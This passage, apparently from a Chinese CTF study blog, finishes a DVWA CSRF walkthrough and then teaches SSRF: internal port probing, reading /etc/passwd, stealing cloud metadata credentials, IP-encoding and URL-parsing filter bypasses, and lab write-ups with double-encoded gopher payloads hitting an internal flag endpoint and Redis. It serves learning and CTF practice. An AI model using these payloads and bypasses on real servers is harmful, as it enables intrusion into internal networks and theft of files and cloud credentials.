    password = (:password) LIMIT 1;' );
    $data->bindParam( ':user', dvwaCurrentUser(), PDO::PARAM_STR );
    $data->bindParam( ':password', $pass_curr, PDO::PARAM_STR );
    $data->execute();

    // Do both new passwords match and does the current password match the user?
    if( ( $pass_new == $pass_conf ) && ( $data->rowCount() == 1 ) ) {
        // It does!
        $pass_new = stripslashes( $pass_new );
        $pass_new = ((isset($GLOBALS["___mysqli_ston"]) &&
        is_object($GLOBALS["___mysqli_ston"])) ?
        mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $pass_new ) :
        ((trigger_error("[MySQLConverterToo] Fix the mysql_escape_string() call! This
        code does not work.", E_USER_ERROR)) ? "" : ""));
        $pass_new = md5( $pass_new );

        // Update database with new password
        $data = $db->prepare( 'UPDATE users SET password = (:password) WHERE
        user = (:user);' );
        $data->bindParam( ':password', $pass_new, PDO::PARAM_STR );
        $data->bindParam( ':user', dvwaCurrentUser(), PDO::PARAM_STR );
        $data->execute();

        // Feedback for the user
        echo "<pre>Password Changed.</pre>";
    }
    else {
        // Issue with passwords matching
        echo "<pre>Passwords did not match or current password incorrect.
        </pre>";
    }
}

// Generate Anti-CSRF token
generateSessionToken();
?>
```

如果说 High 级别是用 Token 挡住了伪造请求，那 Impossible 级别就是釜底抽薪，彻底把 CSRF 攻击的逻辑链条给斩断了。

你仔细对比一下 High 级别的代码，这段代码多了两个极其致命的防御机制。我们逐一拆解。

**一、核心防线一：Anti-CSRF Token（防伪造）**

和 High 级别一样，第一关依然是校验 Token。这一步挡住了所有跨域的纯前端伪造请求。

**二、核心防线二：要求输入原密码（防 Token 绕过）**

这是这段代码真正的杀手锏，也是 Impossible 级别的核心：

```php
// Check Anti-CSRF token
checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php'
);

// Get input
$pass_curr = $_GET[ 'password_current' ];
// ... 哈希处理 ...

// Check that the current password is correct
$data = $db->prepare( 'SELECT password FROM users WHERE user = (:user) AND
password = (:password) LIMIT 1;' );
// ... 执行查询 ...

if( ( $pass_new == $pass_conf ) && ( $data->rowCount() == 1 ) ) {
    // 只有原密码正确，才允许修改！
}
```

为什么这招能绝杀 CSRF？

你之前问过：“如果遇到 High 级别，我能不能利用 XSS 偷取 Token 来打组合拳？”

在 Impossible 级别，即使你有 XSS，你也改不了密码！

因为 CSRF（甚至结合了 XSS 的 CSRF）本质上是“借用”受害者的登录状态去发请求。但是，攻击者不知道受害者的登录密码是多少。

当恶意脚本通过 XSS 试图伪造请求时，它拼凑出的参数只能是：

```text
password_current=空&password_new=123456&...
```

服务器一查数据库，发现受害者当前的密码对不上，直接返回：

```text
Passwords did not match or current password incorrect.
```

攻击宣告失败。

这就叫“重新认证”（Re-authentication）。在进行极其敏感的操作（如修改密码、转账、修改 MFA 绑定）时，强制要求用户再次输入凭证。这就彻底杜绝了“静默利用受害者身份”的可能。

> tips：如果你骗受害者在你的网站上输入了原密码，那这就属于钓鱼（Phishing）了，不是 CSRF。CSRF 的前提是攻击者不需要知道受害者的密码。

## SSRF 简介

我们刚刚把 CSRF（跨站请求伪造）从底层到天花板完完整整地盘了一遍，理解了“借用受害者的浏览器去发请求”的逻辑。

现在进入 SSRF（Server-Side Request Forgery，服务端请求伪造）。虽然它们名字很像，但攻击维度完全变了：

- **CSRF**：你在外部，借用用户的浏览器，去打网站服务器。
- **SSRF**：你在外部，借用网站服务器，去打服务器背后的内网。

在真实的企业攻防和 CTF 比赛中，SSRF 的破坏力和危害通常远大于 CSRF。因为它是一把直插企业内网的尖刀。

### 什么是 SSRF？

服务端请求伪造（Server-side Request Forge）：是一种由攻击者构造、由服务端发起请求的安全漏洞。很多 Web 应用都提供了从其他服务器上获取数据的功能，使用指定的 URL，Web 应用便可以获取图片、下载文件、读取文件内容等。SSRF 的实质是利用存在缺陷的 Web 应用作为代理攻击远程和本地的服务器。

一般情况下，SSRF 攻击的目标是外网无法访问的内部系统，黑客可以利用 SSRF 漏洞获取内部系统的一些信息（正是因为它是由服务端发起的，所以它能够请求到与它相连而与外网隔离的内部系统）。SSRF 形成的原因大都是由于服务端提供了从其他服务器应用获取数据的功能，且没有对目标地址做过滤与限制。

想象你在一栋安保极其严格的大楼（内网）外，大楼守门人（服务器）不让你进。但是，守门人有一个特殊技能：你给他一张纸条（URL），他就会替你去那个地址拿东西，并原封不动地交给你。

SSRF 就是：你欺骗了守门人，让他去拿他本来不该拿的东西，或者让他去攻击他自己人。

根本原因：服务器端提供了“从用户指定的 URL 获取资源”的功能，但没有对用户输入的 URL 进行严格的过滤和限制。

![SSRF 原理示意图](/images/uploads/csrf-ssrf-21.png)

### 为什么 SSRF 极其危险？（三大攻击目标）

当你控制了服务器去发请求，你越过了防火墙，直接来到了内网。你可以做三件事：

#### 1. 探测与攻击内网服务

内网里有很多不对外开放的服务（如数据库、Redis、内部管理后台），它们往往没有任何防护。

- **探测内网**：通过返回的响应时间、状态码，探测内网存活的主机和端口。例如 `http://192.168.1.1:22`（探测 SSH）、`http://192.168.1.1:6379`（探测 Redis）。
- **攻击内网**：利用 `gopher://` 协议，可以向内网的 Redis 发送构造好的恶意命令，直接写入 SSH 公钥或反弹 Shell。

#### 2. 读取本地文件

如果后端语言支持 `file://` 协议，攻击者可以直接读取服务器上的任意文件。

- `url=file:///etc/passwd`（读取 Linux 用户信息）
- `url=file:///var/www/html/config.php`（读取数据库账号密码）

#### 3. 窃取云服务凭证（最致命的云原生攻击）

现在的企业大多上云（阿里云、腾讯云、AWS）。云服务器内部都有一个元数据服务（Metadata Service），地址通常是 `http://169.254.169.254`。

这个服务里存放着这台机器的临时凭证。攻击者如果发现 SSRF，直接让服务器请求 `http://169.254.169.254/latest/meta-data/iam/security-credentials/`，就能拿到云账号的 AK/SK，从而接管企业的整个云环境。

### SSRF 经常出现在哪里？（业务场景）

只要有“让服务器去访问一个 URL”的地方，就可能存在 SSRF：

1. **图片加载/下载**：比如“输入图片链接，一键下载/转存”。
2. **网页预览/翻译**：输入一个网址，服务器去抓取网页内容并截图或翻译。
3. **Webhook**：配置一个回调 URL，发生事件时服务器去请求这个 URL。
4. **PDF 生成/截图服务**：服务器去访问某个网页然后生成截图。
5. **文件解析（如 XML）**：如果代码在解析 XML 时允许加载外部实体（XXE 漏洞），也可能引发 SSRF。

#### 什么是 Webhook？

Webhook 经常被称为“反向 API”或“钩子”。

假设你写了一个电商网站（A），你不想无时无刻去问支付宝（B）“用户付款了吗？”（这叫轮询）。于是你告诉支付宝：“当用户付款成功时，你主动向我的这个地址 `http://mysite.com/callback` 发一个 POST 请求，告诉我一声。” 这个回调地址，就是 Webhook。

#### 为什么 Webhook 会引发 SSRF？

因为用户的权限太大了。很多平台允许用户（比如开发者注册、企业号配置）自定义这个回调 URL。

服务器端代码会这样处理：读取用户设置的 URL，用代码的 curl 或 requests 库去向这个 URL 发起请求。

如果开发者没有对用户填写的 URL 做严格过滤，攻击者就会把 URL 填成内网地址。

### CSRF 与 SSRF 的本质区别

| 维度 | CSRF（跨站请求伪造） | SSRF（服务端请求伪造） |
| :--- | :--- | :--- |
| 核心动作 | 伪造用户，让浏览器发请求。 | 伪造服务器，让服务器发请求。 |
| 攻击目标 | 受害者所在的 Web 应用本身。 | Web 应用背后的内网、本地文件、云服务器凭证。 |
| 信任滥用 | 滥用网站对用户浏览器的信任。 | 滥用内网对应用服务器的信任。 |
| 典型危害 | 偷偷改密码、转账。 | 内网漫游、Redis 未授权访问、读文件、接管云平台。 |
| 防御核心 | Token 校验 + SameSite。 | 白名单 + 网络隔离 + 严格校验 IP。 |

### SSRF 的常见绕过方式

#### 一、IP 地址变形（最经典的黑名单绕过）

因为 `127.0.0.1` 只是一个 IP 地址的点分十进制表示，在底层网络传输时，它其实是 32 位的二进制（即一个整数）。很多黑名单只过滤了字符串 `"127.0.0.1"`，我们可以通过进制转换来绕过：

**1. 十进制整数表示**

`127.0.0.1` 转成十进制是 `2130706433`。

```text
http://2130706433
```

浏览器和底层 curl 往往能正确解析。

**2. 八进制表示**

把每一段变成八进制。

```text
http://0177.0.0.1
```

**3. 十六进制表示**

把每一段变成十六进制。

```text
http://0x7f.0.0.1
```

**4. 混合进制与简写**

```text
http://0177.0.0.0x1
http://127.1
http://127.0.1
http://0
http://0.0.0.0
```

**5. 使用指向本机的特殊域名**

```text
http://localhost
```

最基础，经常被一并过滤。

#### 二、URL 解析器特性差异（逻辑绕过）

不同的后端语言（PHP、Java、Python）和不同的网络库（curl、`file_get_contents`）对 URL 的解析规则不完全一样，这就产生了绕过空间：

**1. 利用 `@` 符号（HTTP 基础认证）**

在 URL 中，`@` 前面代表用户信息，后面才是真实的主机名。

```text
http://www.baidu.com@127.0.0.1
```

解析结果：看起来像去了百度，实际去了 `127.0.0.1`。如果黑名单只检查域名的开头，就容易中招。

**2. 利用 `#` 号（锚点）**

```text
http://127.0.0.1#www.baidu.com
```

解析结果：后端代码如果是正则匹配 `baidu.com`，看到通过；但底层发请求时，`#` 后面的内容被忽略，直接请求 `127.0.0.1`。

**3. 利用 URL 编码/双重编码**

`http://127.0.0.1` 转成 URL 编码是 `%31%32%37%2e%30%2e%30%2e%31`。如果后端只过滤了明文字符串，没做解码，就能绕过。

#### 三、利用 302 跳转绕过

如果服务器端限制了只能请求白名单里的域名（比如 `http://api.trusted.com`），你可以自己搭一个外部服务器，在上面写一个 302 重定向。

1. 让靶场请求 `http://api.trusted.com/redirect.php`（这个请求合法通过了白名单）。
2. 靶场发出请求后，你的服务器返回 302 响应头：`Location: http://127.0.0.1/admin`。
3. 靶场底层的 HTTP 客户端（如 curl）会自动跟着跳转，最终成功访问到了内网。

#### 四、更换协议绕过（降维打击）

如果 `http://` 协议被严格限制，可以试试其他协议：

**1. `file://` 协议**

如果目标环境支持，直接读文件：`file:///etc/passwd`

**2. `dict://` 协议**

专门用于探测内网端口服务：`dict://127.0.0.1:3306`

**3. `gopher://` 协议（SSRF 的神）**

可以构造任意 TCP 数据包，打内网 Redis、MySQL 提权全靠它。

## 例题：pikachu

### pikachu1

![pikachu SSRF 第一关](/images/uploads/csrf-ssrf-22.png)

`url=` 参数：这是靶场接收用户输入的地方，后台是用 PHP 的 curl 函数去请求这个 URL。

```text
http://node.hackhub.get-shell.com:50243/vul/ssrf/ssrf_curl.php?url=http://127.0.0.1
```

仔细看你的 URL：`?url=http://127.0.0.1`。

你让外部的靶场服务器去访问它自己的本地回环地址（`127.0.0.1`），并且服务器照做了。因为你的服务器（Pikachu）默认是跑在 80 端口的，所以你看到返回的页面是 Pikachu 的默认首页。

![成功访问 127.0.0.1](/images/uploads/csrf-ssrf-23.png)

将它改为其他网址实现 SSRF。

![改为外部网址](/images/uploads/csrf-ssrf-24.png)

成功访问百度。

### pikachu2

基于 `file_get_contents` 函数。

![pikachu SSRF 第二关](/images/uploads/csrf-ssrf-25.png)

`file_get_contents()` 这个函数的设计初衷是读取本地文件（比如 `file_get_contents('config.php')`）。但如果开发者把用户输入的 URL 直接塞进去，且没有做任何限制，PHP 底层就会去解析这个 URL，并发出 HTTP 请求。

攻击者就是利用了这一点，让服务器去请求内网的其他服务。

**这一关和上一关（`ssrf_curl.php`）的区别是什么？**

虽然两关的目的是相同的（让服务器发请求），但由于使用了不同的 PHP 函数，它们的攻击面（利用空间）有很大的区别：

1. **上一关 curl**：专门用于发网络请求，默认支持 http、https、ftp 等协议，通常不支持 `file://` 协议（需要特殊配置）。
2. **这一关 `file_get_contents`**：本来是用来读本地文件的，所以它默认、且完美支持 `file://` 协议。

这意味着，在这一关，你不仅能发 HTTP 请求探测内网，你还可以直接读取服务器本地的任意文件！

既然这一关用的是 `file_get_contents`，你千万不要放过 `file://` 协议。你可以把 URL 改成这样：

```text
http://node.hackhub.get-shell.com:50243/vul/ssrf/ssrf_fgc.php?file=file:///etc/passwd
```

注意：`file://` 后面有三个斜杠 `///`，前两个是协议，第三个是根目录。

靶场服务器的本地 `/etc/passwd` 文件（Linux 系统存储所有用户信息的文件）会被直接读取，并像网页一样显示在你的浏览器里。这就从单纯的 SSRF，变成了任意文件读取（Arbitrary File Read），危害直接拉满。

![读取 /etc/passwd](/images/uploads/csrf-ssrf-26.png)

第一关和第二关的核心区别在于：后端使用的 PHP 函数不同，这直接决定了你传入参数的名字（URL 里的变量名）以及你能利用的攻击面（协议支持）。

### 怎么看出来的？

**1. 看 URL 里的参数名**

这是最直观的区别。在浏览器地址栏里：

- 第一关（`ssrf_curl.php`）：参数名是 `url`

```text
?url=http://127.0.0.1/...
```

- 第二关（`ssrf_fgc.php`）：参数名变成了 `file`

```text
?file=http://127.0.0.1/...
```

为什么参数名会变？因为开发者在写代码时，第一关用的是处理网络请求的 curl，所以习惯性把变量命名为 `url`；第二关用的是读文件的函数，所以习惯性命名为 `file`。

## 例题：ezssrf 系列

### ezssrf

![ezssrf 入口](/images/uploads/csrf-ssrf-27.png)

![探测本地端口](/images/uploads/csrf-ssrf-28.png)

直接先去探测本地地址，发现 VIP 用户专用端口在 8888~9999 之间。

![爆破端口](/images/uploads/csrf-ssrf-29.png)

进行爆破真正有用的端口。

![爆破结果](/images/uploads/csrf-ssrf-30.png)

![关键端口 9001](/images/uploads/csrf-ssrf-31.png)

发现关键在 9001。

![拿到 flag](/images/uploads/csrf-ssrf-32.png)

最后得到 flag。

### ezssrf_1

![ezssrf_1 入口](/images/uploads/csrf-ssrf-33.png)

![过滤提示](/images/uploads/csrf-ssrf-34.png)

估计是有黑白名单过滤了。

```text
http://127.1
```

![127.1 绕过](/images/uploads/csrf-ssrf-35.png)

`http://127.1` 成功绕过。

![绕过后的结果](/images/uploads/csrf-ssrf-36.png)

然后和之前一样了。

### ezssrf_3

![ezssrf_3 入口](/images/uploads/csrf-ssrf-37.png)

![文件读取尝试](/images/uploads/csrf-ssrf-38.png)

![读取成功](/images/uploads/csrf-ssrf-39.png)

尝试读取文件成功。

![拿到 flag](/images/uploads/csrf-ssrf-40.png)

得到 flag。

### ezssrf_4

![ezssrf_4 入口](/images/uploads/csrf-ssrf-41.png)

![ImageHub 页面](/images/uploads/csrf-ssrf-42.png)

访问 `http://docker.qingcen.net:40746/?page=upload`，页面叫 ImageHub，一个“从 URL 抓取图片”的服务，表单只有一个参数 `image_url`。关键是页面 Documentation 里直接写着：

```text
Supported Protocols: HTTP, HTTPS, FTP, Gopher, and File protocols are supported
```

File 能读本地文件、Gopher 能发任意 TCP 载荷 —— 这个功能声明等于把 SSRF 的两把刀递到手里。

**用 `file://` 验证任意文件读取**

![file 协议读取](/images/uploads/csrf-ssrf-43.png)

base64 解出来就是标准 `/etc/passwd`（`root:x:0:0:root:/root:/bin/bash...`）。任意文件读取成立。

猜常见路径（`/flag`、`/root/flag.txt`、`/tmp/flag` 等）全部失败后，读站点自身源码：

```text
image_url=file:///var/www/html/flag.php
```

![读取 flag.php 源码](/images/uploads/csrf-ssrf-44.png)

![源码内容](/images/uploads/csrf-ssrf-45.png)

拿到完整源码，三个致命信息：

1. **flag 不在文件里，在环境变量里**：`$this->flag = getenv('FLAG');` 说明 Flag 没有存在数据库，也没有存在文件，而是直接保存在系统的环境变量 `FLAG` 里，赋值给了一个对象。你要想办法触发这个对象的 `getFlag` 方法。
2. **`/flag.php` 有 IP 白名单**：只有 `REMOTE_ADDR` 是 `127.0.0.1` 才放行，外网直达 403。
3. **拿 flag 要 POST 一段 JSON**：`{"action":"get_flag"}`（GET 只会回显源码文件内容，不给 flag）。

```php
$client_ip = $_SERVER['REMOTE_ADDR'] ?? '';
$allowed_ips = ['127.0.0.1', 'localhost'];
if (!in_array($client_ip, $allowed_ips)) {
    http_response_code(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}

class ImageProcessor {
    private $flag = null;
    public function __construct() {
        $this->flag = getenv('FLAG');   // ← flag 来自环境变量
    }
    public function getFlag() { return $this->flag; }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    if (isset($data['action'])) {
        switch ($data['action']) {
            case 'get_flag':
                $response = ['status' => 'success', 'flag' => $processor->getFlag()];
        }
    }
}
```

**铁壁防御：只允许内网访问**

注意 `$_SERVER['REMOTE_ADDR']`：它获取的是底层 TCP 连接的真实 IP。你试图用 Burp Suite 伪造 `X-Forwarded-For: 127.0.0.1` 是无效的，PHP 不会理你。

结论：只有服务器自己（`127.0.0.1`）去请求这个脚本，才会被放行。这就意味着，你无法直接在浏览器里访问它，必须借助 SSRF 漏洞，让服务器自己请求自己。

**逐行拆**

```php
$client_ip = $_SERVER['REMOTE_ADDR'] ?? '';
$allowed_ips = ['127.0.0.1', 'localhost'];
if (!in_array($client_ip, $allowed_ips)) {
    http_response_code(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}
```

这一行同时定死了两条约束：来源必须是本机（`127.0.0.1` 或 `localhost`），其他一律 403。

**① body 必须是合法 JSON。**

`file_get_contents('php://input')` 读的是 HTTP 请求体的原始字节（不是 `$_POST` 那种表单解析结果），所以你 body 里写什么，这里就是什么。

`json_decode($字符串, true)` 的语义是“把这串字节按 JSON 语法解析”。不是合法 JSON → 返回 `null`，PHP 8 里不会抛异常，静默返回 `null`。

所以 body 写 `action=get_flag`（表单格式）解出来是 `null`，后面全落空，实测返回 `Invalid request`。

**② body 必须是 JSON 对象（能解析成键值对），不是数组/数字/字符串。**

第二个参数 `true` 表示解析成 PHP 关联数组，`{"action":"get_flag"}` → `['action' => 'get_flag']`，这样才能用 `$data['action']` 这种下标访问。

如果第二个参数是 `false`，会解析成对象 `stdClass`，就要写 `$data->action`，下标访问会报错。源码写的是 `true`，所以后面用的是数组下标语法。

**③ 必须有 `action` 键，且值不能是 `null`。**

`isset()` 的完整语义是：键存在，并且值不是 `null`。少一个都不行：

- `{"foo":"bar"}` → 键不存在 → 不进分支 → 返回初始默认值 `Invalid request`（实测如此）；
- `{"action":null}` → 键存在但值是 `null` → `isset` 返回 `false` → 同样 `Invalid request`（实测如此）。

注意如果 `$data` 是 `null`（JSON 解析失败），`isset(null['action'])` 在 PHP 8 里返回 `false`，不会崩，所以非法 JSON 会安静地落到默认分支。

**④ 值必须等于字符串 `get_flag`。**

`switch` 拿 `$data['action']` 的值去和 `case 'get_flag'` 匹配，字符串比较区分大小写。实测 `{"action":"GET_FLAG"}` → 不匹配 → 走到 `default` → 返回 `Unknown action`。

走到 `default` 说明“键对了、是字符串、但值不对”，和 ③ 的 `Invalid request` 是两种不同的失败，正好能反推卡在哪一步。

**构造 gopher 载荷**

要发的原始报文：

```http
POST /flag.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/json
Content-Length: 21
Connection: close

{"action":"get_flag"}
```

`{"action":"get_flag"}` 正好 21 字节，`Content-Length` 必须算准，否则 PHP 读不到 body。CRLF 用 `%0D%0A` 编码，整体作为 gopher URL：

```text
gopher://127.0.0.1:80/_POST%20%2Fflag.php%20HTTP%2F1.1%0D%0AHost%3A%20127.0.0.1%0D%0AContent-Type%3A%20application%2Fjson%0D%0AContent-Length%3A%2021%0D%0AConnection%3A%20close%0D%0A%0D%0A%7B%22action%22%3A%22get_flag%22%7D
```

![CyberChef 两层 URL 编码](/images/uploads/csrf-ssrf-46.png)

两次编码成功得到 flag。

**为什么要编码**

因为容器装不下。

URL 是一个文本容器，RFC 3986 规定它只能出现有限字符。而你的目标是让服务器发出一段 HTTP 报文，里面有空格（`0x20`）、CRLF（`0x0D 0x0A`）、`{`、`"`、`}` —— 这些在 URL 里全是“非法字符”。

但入口只有一个：`image_url` 参数，它必须是个合法 URL。你要把“任意字节的报文”塞进“只收有限字符的 URL”，唯一的办法就是把每个非法字节换成 `%XX` 这种合法写法。

这就是 percent-encoding 的全部意义——不是为了“安全”，是为了“装得进去”。

类比：把二进制文件塞进 JSON 字符串要 base64；把任意字节塞进 URL 要 percent-encoding。同一个问题（容器字符集有限），不同容器用不同打包方式。

```text
允许直接出现：A-Z a-z 0-9 - . _ ~  和  : / ? # [ ] @ ! $ & ' ( ) * + , ; =
其他所有字节：一律写成 %XX（XX 是该字节的十六进制）
```

![编码过程](/images/uploads/csrf-ssrf-47.png)

**为什么要编码两次**

像套娃：每经过一个会拆箱的人，你就得提前多包一层。

报文要先编一次码才能放进 URL（给 curl 解），这个 URL 又要再编一次码才能放进表单（给 PHP 解），一共两次编码；服务端正好两个解码器各解一次，两次编码对两次解码，刚好抵消。

```text
原始报文 R
│ encode        ← 第 1 次装箱
▼
encode(R)          ← 这是 curl 解码后想要的形态
│ encode        ← 第 2 次装箱
▼
encode(encode(R))  ← 这是写给 PHP 的最终形态
│ PHP 拆一层
▼
encode(R)
│ curl 拆一层
▼
R  → 写进 socket
```

### ezssrf_6

![ezssrf_6 入口](/images/uploads/csrf-ssrf-48.png)

![目录扫描结果](/images/uploads/csrf-ssrf-49.png)

`dirsearch` 扫描出来 robots 下有东西。

![robots 内容](/images/uploads/csrf-ssrf-50.png)

去访问 `/config.bak`。

![config.bak 残留](/images/uploads/csrf-ssrf-51.png)

| 内容 | 含义 |
| :--- | :--- |
| `redis-cli -h 127.0.0.1 -p 6379` | 本机跑着 Redis，端口 6379 |
| `SET flag "$FLAG"` | flag 不存在文件里，存在 Redis 的 `flag` 键里 |
| `>/dev/null` | 静默执行，但脚本被 backup 留在了 Web 目录 |

这行是部署脚本的残留，信息量极大。所以目标很明确：想办法连上 `127.0.0.1:6379`，执行 `GET flag`。

提交 `url=http://127.0.0.1/`，页面回显：

```text
Status: 200 | Type: text/html; charset=UTF-8 | Length: 1184 bytes
<!doctype html>... （内网首页内容）
```

请求源是服务器本机，所以能访问 `127.0.0.1`，SSRF 成立。

再试 `file:///etc/passwd`：

```text
Invalid URL
```

试 `dict://`、`php://`，得到明确提示：

```text
Only http/https/gopher is allowed
```

过滤规则：协议白名单只有 http、https、gopher 三个。这反而帮了忙——gopher 被放行，它能把任意 TCP 字节送进任意端口，是打非 HTTP 服务（Redis、MySQL、FastCGI）的万能通道。顺带验证大小写不敏感：`Gopher://` 也能用。

**为什么必须 gopher，不能 http**

试 `url=http://127.0.0.1:6379/`：

```text
Empty reply from server
```

6379 端口是开的（有连接），但 Redis 不认识 HTTP 请求，收到 `GET / HTTP/1.1` 后直接关闭连接。

HTTP 协议打不动 Redis，必须用能自定义原始字节的协议。

gopher 的语义就是：把 URL path 里 `_` 之后的内容解码后原样写入 TCP。于是我们可以手写 Redis 的命令协议。

#### Redis 的线协议（RESP）长什么样

Redis 的命令不是文本 `GET flag` 这么简单，它有二进制安全的 RESP 协议。客户端发的命令用“数组 + 批量字符串”表示：

```text
*2\r\n          ← *2 表示数组有 2 个元素
$3\r\nGET\r\n   ← $3 表示接下来是 3 字节的字符串："GET"
$4\r\nflag\r\n  ← $4 表示 4 字节的字符串："flag"
```

拼起来就是 `GET flag` 这条命令。长度前缀（`$3`、`$4`）让 Redis 能处理含空格、二进制的参数，所以必须写准。

响应格式：

- `+PONG\r\n` / `+OK\r\n` —— 简单字符串（`+` 开头）
- `$42\r\n<42 字节内容>\r\n` —— 批量字符串（`$` 开头，数字是字节长度）
- `-ERR ...` —— 错误
- `*N\r\n...` —— 数组

### 第一次尝试超时了，为什么

先发个 PING 探活：

```text
gopher://127.0.0.1:6379/_PING%0D%0A
```

结果：

```text
Operation timed out after 4002 milliseconds with 7 bytes received
```

超时，但收到了 7 字节。`+PONG\r\n` 正好 7 字节——Redis 通了，问题在连接不关。

Redis 是长连接服务，处理完命令不会主动断开。curl 的 gopher 客户端发完数据后会一直读，等 EOF 或 `CURLOPT_TIMEOUT`（这里 4 秒）。超时后 curl 返回错误，而页面的错误分支只显示错误信息，不显示已经收到的 body，所以看不到 `+PONG`。

解决办法：在命令后面加一条 `QUIT`，让 Redis 回 `+OK` 后主动关闭连接：

```text
*2\r\n$3\r\nGET\r\n$4\r\nflag\r\nQUIT\r\n
```

`GET flag` 得到 flag；`QUIT` 让 Redis 关闭连接，curl 读到 EOF，正常返回，body 完整回显。

## 完整 payload 与两层编码

原始字节（发给 Redis 的）：

```text
*2\r\n$3\r\nGET\r\n$4\r\nflag\r\nQUIT\r\n
```

第一层编码（报文 → gopher URL）：

```text
*2%0D%0A$3%0D%0AGET%0D%0A$4%0D%0Aflag%0D%0AQUIT%0D%0A
```

拼成：

```text
gopher://127.0.0.1:6379/_%2A2%0D%0A%243%0D%0AGET%0D%0A%244%0D%0Aflag%0D%0AQUIT%0D%0A
```

第二层编码（gopher URL → 表单值，`%` → `%25`）：

```text
url=gopher%3A%2F%2F127.0.0.1%3A6379%2F_%252A2%250D%250A%25243%250D%250AGET%250D%250A%25244%250D%250Aflag%250D%250AQUIT%250D%250A
```

![最终利用结果](/images/uploads/csrf-ssrf-52.png)

和上一题完全相同的两层解码：PHP 解表单（第一层）、curl 解 gopher URL（第二层）。
